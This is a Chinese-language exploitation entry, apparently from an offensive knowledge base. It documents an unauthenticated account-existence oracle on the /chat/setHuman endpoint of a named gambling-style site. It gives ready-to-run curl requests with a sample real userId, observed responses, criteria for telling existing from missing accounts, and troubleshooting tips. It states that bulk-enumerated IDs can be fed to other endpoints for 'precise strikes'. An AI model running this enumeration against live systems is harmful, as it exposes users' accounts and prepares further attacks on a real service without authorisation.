# POST /api/v1/index.php?module=/chat/setHuman —— 鉴权门前查库的 userId 存在性 oracle

## 0. 一句话结论

`/chat/setHuman` 在验证 accessId/accessToken **之前**就按 `userId` 查库，并用两档仅差大小写与个别字符的文案把「存在 / 不存在」直接回给匿名调用者：

| 情况 | HTTP | 字节数 | data.message |
|---|---|---|---|
| userId 存在 | 200 | 109B | `Invalid AI User.`（首字母 **I** 大写） |
| userId 不存在 | 200 | 109B | `invalid User Id.`（全小写 **i**，且多出 `Id` 后缀） |

两档长度完全相同 → **只能靠文案判读，不能靠字节数判读**。判定结果与调用者是否登录、是谁登录完全无关（带/不带 token 共 8 发对照一致）。

## 1. 前置条件

1. 零账号、零 Cookie、零 token 即可（匿名）。
2. **Host 必须是该 merchantId 对应的 module 路由 API Host，不是站点主域**。从 `GET /?merchantId=<MID>` 返回页的内联 `var CONFIG` 里取；本实例主站 `mrwin888.org` 与 API Host 是两个域，用错 Host 会得到 SPA 兜底页 → 全阴性假结论。
3. 请求体 `application/x-www-form-urlencoded`，`module=` 的值以 `/` 开头。
4. `curl --noproxy '*'` 直连（可选 `--resolve <API_HOST>:443:<ORIGIN_IP>` 钉源站）。走 mitm 代理会改写响应体，是本类目标最常见的假阴性来源。
5. 串行 ≥2s；这是读面，但仍不要并发压。

## 2. 复现请求

```bash
BASE=https://<API_HOST>; R="--resolve <API_HOST>:443:<ORIGIN_IP>"; MID=<merchantId>
C="--noproxy '*' -sk"

# ① 阳性（真实存在的 userId）
curl $C $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/chat/setHuman&merchantId=$MID&userId=457754760&human=0" \
  -w '\n[%{http_code} %{size_download}B]\n'

# ② 阴性（明显不存在的 userId）
curl $C $R -X POST "$BASE/api/v1/index.php" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "module=/chat/setHuman&merchantId=$MID&userId=77777777777&human=0" \
  -w '\n[%{http_code} %{size_download}B]\n'
```

期望原文（实测）：

```
# ①
{"status":"ERROR","data":{"message":"Invalid AI User."},"timestamp":"2026-11-12T01:35:50+00:00","runTime":38}
[200 109B]

# ②
{"status":"ERROR","data":{"message":"invalid User Id."},"timestamp":"2026-11-12T01:35:53+00:00","runTime":37}
[200 109B]
```

## 3. 判据

- **核心**：`message` 字段的**首字母大小写 + 文案本身**决定存在性；两档都返回 HTTP 200 且同为 109B。
- 该分支在鉴权门之前执行：不带 `accessId` / `accessToken` 即可判定。
- 鉴权状态不影响判定：带合法 token、带他人 token、完全不带 token，结论只跟 userId 走（实测 8 发交叉一致）。
- 结论不是「鉴权绕过」（没有拿到任何账号数据），而是**未鉴权的账号存在性 oracle**，可用于批量标定真实账号 ID（枚举出的 ID 可喂给后续 `/transactions/comment` 一类按 txId/uid 定位的接口做精确打击）。

## 4. 常见失败原因

| 现象 | 原因 |
|---|---|
| 200 但回 SPA HTML / 大体积页面 | Host 用了站点主域，不是该 merchantId 的 module 路由 API Host |
| `Invalid Action!` 约 108B | module 名写错 / 该租户未注册该模块（先打 `module=/zzqxNope/zzqxNope` 基线校准） |
| `Invalid Access!` 之类 | 该 module 走的是鉴权分支（说明打错模块或缺 merchantId） |
| 空响应 / TLS 异常 / 响应被改写 | 走了本机或平台 mitm 代理，必须 `--noproxy '*'` |
| 参数没生效 | 忘了 `Content-Type: application/x-www-form-urlencoded`，或把参数放进了 query |
| 两档文案都相同 | 可能取了缓存的固定响应；换一个已知不存在的长 ID 复测，并确认 merchantId 正确 |

## 5. 与库内相邻条目的区别

同网关已有「`/user/searchUser` 三态 oracle（kb#1334）」等条目，但本条是**独立模块 `/chat/setHuman` 的双档文案 oracle**：利用点不同（客服在线状态接口）、判据不同（同长度不同文案，而非 108B/三态）。不互相替代。